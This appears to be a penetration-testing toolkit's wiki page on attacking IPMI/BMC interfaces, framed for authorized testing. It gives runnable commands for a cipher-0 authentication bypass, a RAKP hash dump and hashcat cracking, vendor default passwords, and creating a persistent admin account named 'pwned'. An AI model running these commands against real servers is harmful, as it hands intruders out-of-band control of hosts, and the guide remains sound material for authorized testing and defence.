---
service: ipmi
title: IPMI / BMC
ports: 623
protocol: udp
aliases: ipmi2, bmc, idrac, ilo, imm
---

# IPMI — quick wins

**When you see it:** 623/udp open (IPMI) — the BMC is on the network. Any of the three
paths below (cipher-0 bypass, RAKP hash dump, or default creds) can yield root-level BMC
access, and from there a host-power cycle or SoL console that bypasses the OS entirely.

> Authorized testing only. The MANUAL triage commands are read-only, but `enum-ipmi.sh`
> itself runs `ipmi-brute` against every target (IPMI 1.5 user enumeration + password
> guessing). Expect credential-attempt logging on the BMC and possible lockout effects —
> coordinate with the client before running `auto-enum.sh` against production BMCs.
> Steps marked ✏️ write to the target; BMC changes are persistent across reboots and
> OS reinstalls; clean up (restore passwords, disable created accounts) thoroughly.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-ipmi.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-ipmi.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `623`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `nmap`

### Phase catalog

- **1 / discovery** — IPMI service discovery
- **2 / enumeration** — Default-credential checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v5 real-network sweep (v0.36.23): **HONEST-SKIP**
- v6 real-network sweep (v0.36.24): **LIVE-REAL-FINDING** against `vaporio/ipmi-simulator` at `172.22.0.2` (rc=0) — vaporio/ipmi-simulator wraps OpenIPMI's ipmi_sim serving IPMI 2.0 (lanplus) on 623/udp — the exact probe target the dispatcher expects. Not a mock listener; ipmi_sim is the real OpenIPMI simulator that speaks the IPMI wire protocol.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
sudo nmap -sU -p 623 --script ipmi-version H      # confirm IPMI + version
sudo nmap -sU -p 623 --script ipmi-cipher-zero H  # probe cipher-0 auth bypass
ipmitool -I lanplus -H H -U '' -P '' user list 2>/dev/null  # anonymous probe
```

## Quick wins

**Decision gate after the dispatcher run:**
1. Inspect `$OUT/_cipher_zero_hits.txt` first — any entry there is CRITICAL and
   takes precedence (cipher-0 bypass is a one-command exploit).
2. If cipher-0 is clean, run the dedicated credential sweep:
   `./standalones/creds/default-creds-sweep.py --service ipmi --target H`
   — this is where the vendor-default sweep actually happens; `enum-ipmi.sh`
   itself does not try vendor defaults.
3. Only then move to the RAKP hash dump — it is noisy (one session-open packet
   per user ID) and it only pays off once offline cracking runs.

### Cipher-0 auth bypass — login with any password
```sh
# confirm with nmap first (see Triage), then:
ipmitool -I lanplus -C 0 -H H -U ADMIN -P anything user list
```
*Why:* IPMI 2.0 cipher suite 0 means "no integrity check"; the server accepts any password
for a valid username. Documented by Dan Farmer; affects HP, Dell, Supermicro BMCs and most
other IPMI 2.0 implementations. Replace `ADMIN` with the vendor default username (see table
in Gotchas).

### RAKP hash dump → offline crack (CVE-2013-4786)
```sh
# Metasploit: dump HMAC-SHA1 challenge hashes for all users
msf6 > use auxiliary/scanner/ipmi/ipmi_dumphashes
msf6 auxiliary(ipmi_dumphashes) > set RHOSTS H
msf6 auxiliary(ipmi_dumphashes) > set OUTPUT_FILE /tmp/ipmi-hashes.txt
msf6 auxiliary(ipmi_dumphashes) > run

# crack with hashcat (mode 7300 = IPMI 2.0 RAKP HMAC-SHA1)
hashcat -m 7300 /tmp/ipmi-hashes.txt /usr/share/wordlists/rockyou.txt
```
*Why:* CVE-2013-4786 is an IPMI 2.0 **protocol property**, not a vendor bug — the RAKP
handshake reveals a per-user HMAC-SHA1 hash to any client that initiates a session with no
prior auth. Every IPMI 2.0 implementation is affected. Recovered plaintext passwords work
against the BMC web UI, SSH (if enabled), and the IPMI LAN interface.

### Default credentials
```sh
# try vendor defaults before anything else
ipmitool -I lanplus -H H -U root    -P calvin    user list   # Dell iDRAC
ipmitool -I lanplus -H H -U ADMIN   -P ADMIN     user list   # Supermicro
ipmitool -I lanplus -H H -U USERID  -P PASSW0RD  user list   # IBM IMM
ipmitool -I lanplus -H H -U Administrator -P ""  user list   # HP iLO (randomised — less likely)
```
*Why:* factory defaults are frequently left unchanged, especially on out-of-band management
interfaces that staff rarely log into.

### BMC password reset / account creation ✏️
```sh
# once you have auth (cipher-0 or cracked creds):
ipmitool -I lanplus -C 0 -H H -U ADMIN -P anything user set password 2 NewP@ss123
# or create a new admin account (user ID 3):
ipmitool -I lanplus -C 0 -H H -U ADMIN -P anything user set name     3 pwned
ipmitool -I lanplus -C 0 -H H -U ADMIN -P anything user set password 3 NewP@ss123
ipmitool -I lanplus -C 0 -H H -U ADMIN -P anything user priv         3 4  # 4 = ADMINISTRATOR
ipmitool -I lanplus -C 0 -H H -U ADMIN -P anything user enable       3
```
*Why:* BMC admin access gives serial-over-LAN (SoL) console to the host OS, virtual media
mount, and power control — effectively physical-level access over the network.

## aranum helpers
- `aranumtoolkit/network/enum-ipmi.sh` — runs **three** NSE scripts via nmap on every
  target: `ipmi-version`, `ipmi-cipher-zero`, and `ipmi-brute`. Full scan output lives at
  `$OUT/nmap-ipmi.{nmap,gnmap,xml}`, confirmed cipher-zero hits are extracted to
  `$OUT/_cipher_zero_hits.txt`, and the `$OUT/_hints.txt` file carries the operator-only
  Metasploit / hashcat / ipmitool follow-ups (none of which the dispatcher runs itself).
- `standalones/creds/default-creds-sweep.py --service ipmi` — the actual vendor-default
  sweep. The ipmi dispatcher **does not** try `root/calvin` / `ADMIN/ADMIN` / `USERID/PASSW0RD`
  itself; drive that step from here.
- `ipmitool ... sol activate` — Serial-over-LAN console once auth is in hand. Listed in
  `_hints.txt` for a reason: SoL writes to the host OS, so coordinate first.

## Gotchas
- `-I lanplus` requires IPMI 2.0; use `-I lan` for IPMI 1.5 targets (older gear).
- The `ipmi_dumphashes` module sends a session-open packet per user ID (1–30 by default);
  this is visible in BMC logs — it's not stealthy.
- HP iLO passwords are randomized at the factory and printed on a sticker; cipher-0 and
  RAKP dump are the reliable paths there.
- IPMI over LAN is sometimes firewalled to a dedicated management VLAN; if 623/udp is not
  reachable from the test network, check for a web BMC UI on 443/80 (iDRAC, iLO, IPMI web)
  and pivot through it instead.
- After a successful password reset, the original password is gone — coordinate with the
  client before running ✏️ steps.

## Sources
- Rapid7 "A Penetration Tester's Guide to IPMI and BMCs"; HackTricks `623-udp-ipmi`;
  Hackviser IPMI; amandaguglieri hackinglife IPMI; Dan Farmer "Sold Down the River" (2013).

The IPMI dispatcher hard-depends on `ipmitool`. Missing it produces a skipping line and no artifacts — install ipmitool from the distro repo before running, since `nmap`'s ipmi-version script alone does not recover PSK hashes.

<!-- rev10:capabilities:start -->
<!-- synced from enum-ipmi.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--targets`

### External tools used

`hashcat`, `ipmitool`, `nmap`

### CVEs / KB references

- [CVE-2013-4786](https://nvd.nist.gov/vuln/detail/CVE-2013-4786)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-ipmi.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `vaporio/ipmi-simulator`

**Wire-protocol surface:** vaporio/ipmi-simulator wraps OpenIPMI ipmi_sim on 623/udp (v6 pattern retained).

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.05s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

